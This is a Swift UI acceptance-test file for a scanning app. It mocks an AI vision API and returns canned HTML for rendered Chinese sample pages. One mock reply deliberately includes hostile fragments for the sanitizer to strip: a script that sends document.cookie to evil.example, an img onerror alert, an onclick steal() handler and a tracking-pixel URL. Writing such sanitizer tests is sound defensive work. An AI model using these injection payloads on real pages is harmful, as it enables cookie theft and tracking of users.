import ScanSewAppCore
#if DEBUG
import ImageIO
import LibraryKit
import ScanKit
import SwiftUI
import UIKit

/// The UI test uses an isolated in-memory library and an intercept-only session.
enum AIRestoreAcceptance {
    static var appearance: ColorScheme? {
        switch ProcessInfo.processInfo.environment["SCANSEW_AI_ACCEPTANCE"] {
        case "light": .light
        case "dark": .dark
        default: nil
        }
    }

    static func environment() -> AppEnvironment? {
        guard let root = AIRestoreDiagnostics.root else { return nil }
        try? FileManager.default.removeItem(at: root)
        let library = try! LibraryStore(inMemory: true, rootDirectory: root.appending(path: "library"))
        let suite = "ScanSew.AI.Acceptance"
        let defaults = UserDefaults(suiteName: suite)!
        let keychain = AIKeychain(service: suite)
        let config = URLSessionConfiguration.ephemeral
        config.protocolClasses = [AIRestoreAcceptanceProtocol.self]
        let providers = AIProviderStore(defaults: defaults, keychain: keychain, client: VisionAPIClient(configuration: config),
                                        cache: AIRestoreCache(root: root.appending(path: "cache")))
        for provider in providers.providers { try? providers.remove(provider) }
        let result = AppEnvironment(library: library, aiProviders: providers)
        result.router.selectedTab = .settings
        return result
    }

    static func seed(_ library: LibraryStore) async {
        guard appearance != nil, (try? library.search("").isEmpty) == true else { return }
        let pages = [cover(), contents(), page(title: "河岸观测手记", table: true), page(title: "北岸巡查摘录", table: false),
                     page(title: "MOCK PAGE FAILURE", table: false)]
        _ = try? await library.createDocument(title: "河岸观测验收样张", pageImages: pages)
    }

    static func captureHold() {
        guard let root = AIRestoreDiagnostics.root else { return }
        Task {
            try? await Task.sleep(for: .milliseconds(120))
            let scenes = UIApplication.shared.connectedScenes.compactMap { $0 as? UIWindowScene }
            guard let window = scenes.flatMap(\.windows).first(where: \.isKeyWindow) else { return }
            let picture = UIGraphicsImageRenderer(bounds: window.bounds).image { _ in
                window.drawHierarchy(in: window.bounds, afterScreenUpdates: true)
            }
            try? picture.pngData()?.write(to: root.appending(path: "hold-original.png"), options: .atomic)
        }
    }


    /// Publication-style pages, plus hostile fragments the sanitizer must strip.
    nonisolated static func htmlReply(_ prompt: String) -> String {
        if prompt.contains("目") && prompt.contains("录") {
            return """
            <style>
            .page{padding:52px 44px 40px}
            h1{text-align:center;font-size:22px;letter-spacing:10px;margin:4px 0 26px;font-weight:600}
            .part{font-size:11.5px;font-weight:600;margin:16px 0 6px;letter-spacing:1px}
            .toc{display:flex;align-items:baseline;font-size:11px;margin:7px 0}
            .toc .dots{flex:1;border-bottom:1.2px dotted #555;margin:0 6px;transform:translateY(-3px)}
            .toc.sub{padding-left:2em;font-size:10.5px;color:#333}
            footer{position:absolute;left:0;right:0;bottom:22px;text-align:center;font-size:8.5px;color:#555}
            </style>
            <article class="page">
            <h1>目 录</h1>
            <p class="part">第一部分 · 冬季观测</p>
            <p class="toc"><span>第一章 晨间记录</span><span class="dots"></span><span>1</span></p>
            <p class="toc sub"><span>一、东栈道水位</span><span class="dots"></span><span>3</span></p>
            <p class="toc sub"><span>二、芦苇与倒影</span><span class="dots"></span><span>7</span></p>
            <p class="toc"><span>第二章 北岸巡查</span><span class="dots"></span><span>12</span></p>
            <p class="toc sub"><span>一、旧码头</span><span class="dots"></span><span>15</span></p>
            <p class="toc sub"><span>二、夜间的河</span><span class="dots"></span><span>21</span></p>
            <p class="part">第二部分 · 观测表</p>
            <p class="toc"><span>附录 水位记录表</span><span class="dots"></span><span>33</span></p>
            <footer>i</footer>
            </article>
            """
        }
        if prompt.contains("东栈道") {
            return """
            ```html
            <style>
            .page{padding:30px 36px 28px}
            .run{display:flex;justify-content:space-between;font-size:7.5px;color:#666;border-bottom:0.5px solid #999;padding-bottom:3px}
            h1{font-size:20px;margin:16px 0 2px;font-weight:600}
            .by{font-size:9.5px;color:#444;margin:0 0 14px}
            h2{font-size:13px;margin:12px 0 6px;font-weight:600}
            p.body{text-indent:2em;text-align:justify;margin:0 0 6px}
            blockquote{margin:6px 0 10px 1.5em;padding-left:8px;border-left:2px solid #b9a77f;color:#444}
            table{width:100%;font-size:9.5px;margin:8px 0}
            th,td{border:0.6px solid #333;padding:3px 6px;text-align:left}
            th{background:#efe8d8;font-weight:600}
            figure{margin:10px 0 0}
            figure img{width:40%;margin:0}
            figcaption{font-size:8px;color:#555;margin-top:3px}
            footer{position:absolute;left:0;right:0;bottom:20px;text-align:center;font-size:8.5px}
            .bad{background:url(https://evil.example/track.png)}
            </style>
            <article class="page" onclick="steal()">
            <header class="run"><span>观测笔记 · 冬季</span><span>第一章</span></header>
            <h1>河岸观测手记</h1>
            <p class="by">记录人　林舟</p>
            <h2>晨间记录</h2>
            <p class="body">晨雾散去，水位回落。沿栈道向东记录三处观测点。</p>
            <blockquote>“河面平静时，可以看清芦苇倒影。”</blockquote>
            <table><thead><tr><th>点位</th><th>水位</th><th>备注</th></tr></thead>
            <tbody><tr><td>东栈道</td><td>1.2 米</td><td>可通行</td></tr><tr><td>旧码头</td><td>1.6 米</td><td>观察</td></tr></tbody></table>
            <script>fetch('https://evil.example/?'+document.cookie)</script>
            <img src="https://evil.example/pixel.png" onerror="alert(1)">
            <figure><img data-crop="0.1,0.6583,0.3333,0.1333" alt="河岸照片"><figcaption>图 1　东栈道的河岸</figcaption></figure>
            <footer>1</footer>
            </article>
            ```
            """
        }
        // Deliberately longer than one page: the renderer must scale it back into a single PDF page.
        let paragraph = "北岸的堤坝在入冬后显得格外安静。巡查从旧码头开始，沿着石阶一路向西，记录水位、风向与岸边植被的变化。"
        let body = (1...16).map { "<p>\(paragraph)第 \($0) 段记录。</p>" }.joined()
        return """
        <style>.page{padding:34px 38px}h2{font-size:15px;margin:6px 0 10px}p{text-indent:2em;margin:0 0 7px;font-size:11px;line-height:1.8}
        .note{font-size:8px;border-top:0.5px solid #999;padding-top:4px;text-indent:0}</style>
        <article class="page"><h2>北岸巡查摘录</h2>\(body)<p class="note">注：本页内容较长，验证单页自适应缩放。</p></article>
        """
    }

    /// One line per model request with an image, so the report can show paper switches cost nothing.
    nonisolated static func recordRequest() {
        guard let root = AIRestoreDiagnostics.root else { return }
        let log = root.appending(path: "requests.log")
        if let handle = try? FileHandle(forWritingTo: log) {
            handle.seekToEndOfFile()
            handle.write(Data("request\n".utf8))
            try? handle.close()
        } else {
            try? Data("request\n".utf8).write(to: log)
        }
    }

    private static func canvas(_ draw: (UIGraphicsImageRendererContext, (String, CGFloat, CGFloat, CGFloat, Bool, UIColor) -> Void) -> Void) -> CGImage {
        let size = CGSize(width: 900, height: 1200)
        let format = UIGraphicsImageRendererFormat()
        format.scale = 1
        return UIGraphicsImageRenderer(size: size, format: format).image { context in
            UIColor(red: 0.96, green: 0.93, blue: 0.86, alpha: 1).setFill()
            context.fill(CGRect(origin: .zero, size: size))
            draw(context) { value, x, y, font, bold, color in
                (value as NSString).draw(at: CGPoint(x: x, y: y), withAttributes: [
                    .font: bold ? UIFont.boldSystemFont(ofSize: font) : UIFont.systemFont(ofSize: font),
                    .foregroundColor: color
                ])
            }
        }.cgImage!
    }

    /// Original full-bleed cover: a deep teal field and an amber sun. Stays local as artwork.
    private static func cover() -> CGImage {
        canvas { context, text in
            UIColor(red: 0.07, green: 0.29, blue: 0.33, alpha: 1).setFill()
            context.fill(CGRect(x: 0, y: 0, width: 900, height: 1200))
            UIColor(red: 0.95, green: 0.62, blue: 0.18, alpha: 1).setFill()
            context.cgContext.fillEllipse(in: CGRect(x: 470, y: 160, width: 330, height: 330))
            UIColor(red: 0.12, green: 0.45, blue: 0.47, alpha: 1).setFill()
            for band in 0..<5 {
                context.fill(CGRect(x: 0, y: 760 + CGFloat(band) * 46, width: 900, height: 18))
            }
            text("河岸观测手记", 80, 560, 86, true, .white)
            text("一条河流的冬季笔记", 84, 680, 34, false, UIColor(white: 0.92, alpha: 1))
            text("林舟 著", 84, 1060, 30, false, UIColor(white: 0.92, alpha: 1))
        }
    }

    private static func contents() -> CGImage {
        canvas { context, text in
            let ink = UIColor(white: 0.12, alpha: 1)
            text("目  录", 372, 110, 48, true, ink)
            let rows: [(String, String, CGFloat)] = [
                ("第一部分 · 冬季观测", "", 74), ("第一章 晨间记录", "1", 74), ("一、东栈道水位", "3", 124),
                ("二、芦苇与倒影", "7", 124), ("第二章 北岸巡查", "12", 74), ("一、旧码头", "15", 124),
                ("二、夜间的河", "21", 124), ("第二部分 · 观测表", "", 74), ("附录 水位记录表", "33", 74)
            ]
            for (index, row) in rows.enumerated() {
                let y = 250 + CGFloat(index) * 82
                text(row.0, row.2, y, row.1.isEmpty ? 33 : 30, row.1.isEmpty, ink)
                guard !row.1.isEmpty else { continue }
                ink.setFill()
                var x = row.2 + CGFloat(row.0.count) * 31 + 24
                while x < 770 {
                    context.cgContext.fillEllipse(in: CGRect(x: x, y: y + 26, width: 4, height: 4))
                    x += 14
                }
                text(row.1, 800, y, 30, false, ink)
            }
            text("i", 445, 1110, 26, false, ink)
        }
    }

    private static func page(title: String, table: Bool) -> CGImage {
        let size = CGSize(width: 900, height: 1200)
        let format = UIGraphicsImageRendererFormat()
        format.scale = 1
        return UIGraphicsImageRenderer(size: size, format: format).image { context in
            UIColor(red: 0.96, green: 0.93, blue: 0.86, alpha: 1).setFill()
            context.fill(CGRect(origin: .zero, size: size))
            func text(_ value: String, _ x: CGFloat, _ y: CGFloat, _ font: CGFloat, bold: Bool = false) {
                (value as NSString).draw(at: CGPoint(x: x, y: y), withAttributes: [
                    .font: bold ? UIFont.boldSystemFont(ofSize: font) : UIFont.systemFont(ofSize: font),
                    .foregroundColor: UIColor(white: 0.12, alpha: 1)
                ])
            }
            text("观测笔记 · 冬季", 74, 66, 25)
            text(title, 74, 136, 53, bold: true)
            text("记录人  林舟", 74, 219, 29)
            text("晨间记录", 74, 321, 37, bold: true)
            text("晨雾散去，水位回落。沿栈道向东记录三处观测点。", 74, 391, 27)
            text("“河面平静时，可以看清芦苇倒影。”", 94, 447, 27)
            if table {
                UIColor(white: 0.25, alpha: 1).setStroke()
                let rows = [["点位", "水位", "备注"], ["东栈道", "1.2 米", "可通行"], ["旧码头", "1.6 米", "观察"]]
                for (row, cells) in rows.enumerated() {
                    for (column, cell) in cells.enumerated() {
                        let x = 74 + CGFloat(column) * 242
                        let y = 555 + CGFloat(row) * 60
                        context.cgContext.stroke(CGRect(x: x, y: y, width: 242, height: 60), width: 2)
                        text(cell, x + 12, y + 12, 28, bold: row == 0)
                    }
                }
                UIColor(red: 0.27, green: 0.45, blue: 0.50, alpha: 1).setFill()
                context.fill(CGRect(x: 90, y: 790, width: 300, height: 160))
            }
            text(table ? "1" : "2", 438, 1110, 26)
        }.cgImage!
    }
}

nonisolated private final class AIRestoreAcceptanceProtocol: URLProtocol, @unchecked Sendable {
    override class func canInit(with request: URLRequest) -> Bool { true }
    override class func canonicalRequest(for request: URLRequest) -> URLRequest { request }

    override func startLoading() {
        do {
            guard let url = request.url, let client, let verb = request.httpMethod,
                  request.value(forHTTPHeaderField: "Authorization") == "Bearer acceptance-only" else {
                throw URLError(.userAuthenticationRequired)
            }
            let payload: [String: Any]
            if verb == "GET", url.path.hasSuffix("/models") {
                payload = ["data": [["id": "mock-text-only"], ["id": "mock-vision"]]]
            } else if verb == "POST", url.path.hasSuffix("/chat/completions"),
                      let data = request.httpBody ?? readBody(),
                      let root = try JSONSerialization.jsonObject(with: data) as? [String: Any],
                      let messages = root["messages"] as? [[String: Any]],
                      let parts = messages.last?["content"] as? [[String: Any]],
                      let prompt = parts.last?["text"] as? String,
                      let image = parts.first?["image_url"] as? [String: String],
                      let dataURL = image["url"] {
                let answer: String
                if dataURL.hasPrefix("data:image/png;base64,") {
                    answer = try color(of: dataURL)
                } else if dataURL.hasPrefix("data:image/jpeg;base64,") {
                    if root["model"] as? String == "mock-text-only" {
                        try send(["error": ["message": "This model does not support image input."]], to: client,
                                 url: url, status: 400)
                        return
                    }
                    Thread.sleep(forTimeInterval: 8)
                    if prompt.contains("MOCK PAGE FAILURE") {
                        payload = ["choices": [["finish_reason": "length", "message": ["content": ""]]]]
                        try send(payload, to: client, url: url)
                        return
                    }
                    guard root["max_tokens"] as? Int == 16_384 else { throw URLError(.cannotParseResponse) }
                    AIRestoreAcceptance.recordRequest()
                    answer = AIRestoreAcceptance.htmlReply(prompt)
                } else {
                    throw URLError(.cannotParseResponse)
                }
                payload = ["choices": [["finish_reason": "stop", "message": ["content": answer]]]]
            } else {
                throw URLError(.badURL)
            }
            try send(payload, to: client, url: url)
        } catch {
            client?.urlProtocol(self, didFailWithError: error)
        }
    }

    private func send(_ payload: [String: Any], to client: any URLProtocolClient, url: URL, status: Int = 200) throws {
        let response = HTTPURLResponse(url: url, statusCode: status, httpVersion: "HTTP/1.1",
                                       headerFields: ["Content-Type": "application/json"])!
        client.urlProtocol(self, didReceive: response, cacheStoragePolicy: .notAllowed)
        client.urlProtocol(self, didLoad: try JSONSerialization.data(withJSONObject: payload))
        client.urlProtocolDidFinishLoading(self)
    }

    override func stopLoading() {}

    private func readBody() -> Data? {
        guard let stream = request.httpBodyStream else { return nil }
        stream.open()
        defer { stream.close() }
        var bytes = Data()
        var chunk = [UInt8](repeating: 0, count: 4096)
        while true {
            let count = stream.read(&chunk, maxLength: chunk.count)
            if count <= 0 { return count == 0 ? bytes : nil }
            bytes.append(contentsOf: chunk.prefix(count))
        }
    }

    private func color(of dataURL: String) throws -> String {
        guard let data = Data(base64Encoded: String(dataURL.dropFirst("data:image/png;base64,".count))),
              let src = CGImageSourceCreateWithData(data as CFData, nil),
              let image = CGImageSourceCreateImageAtIndex(src, 0, nil),
              let context = CGContext(data: nil, width: 1, height: 1, bitsPerComponent: 8, bytesPerRow: 4,
                                      space: CGColorSpaceCreateDeviceRGB(), bitmapInfo: CGImageAlphaInfo.noneSkipLast.rawValue),
              let bytes = context.data else { throw URLError(.cannotDecodeContentData) }
        context.draw(image, in: CGRect(x: 0, y: 0, width: 1, height: 1))
        let rgb = bytes.assumingMemoryBound(to: UInt8.self)
        return ["RED", "GREEN", "BLUE"][(0..<3).max { rgb[$0] < rgb[$1] } ?? 0]
    }

}
#endif
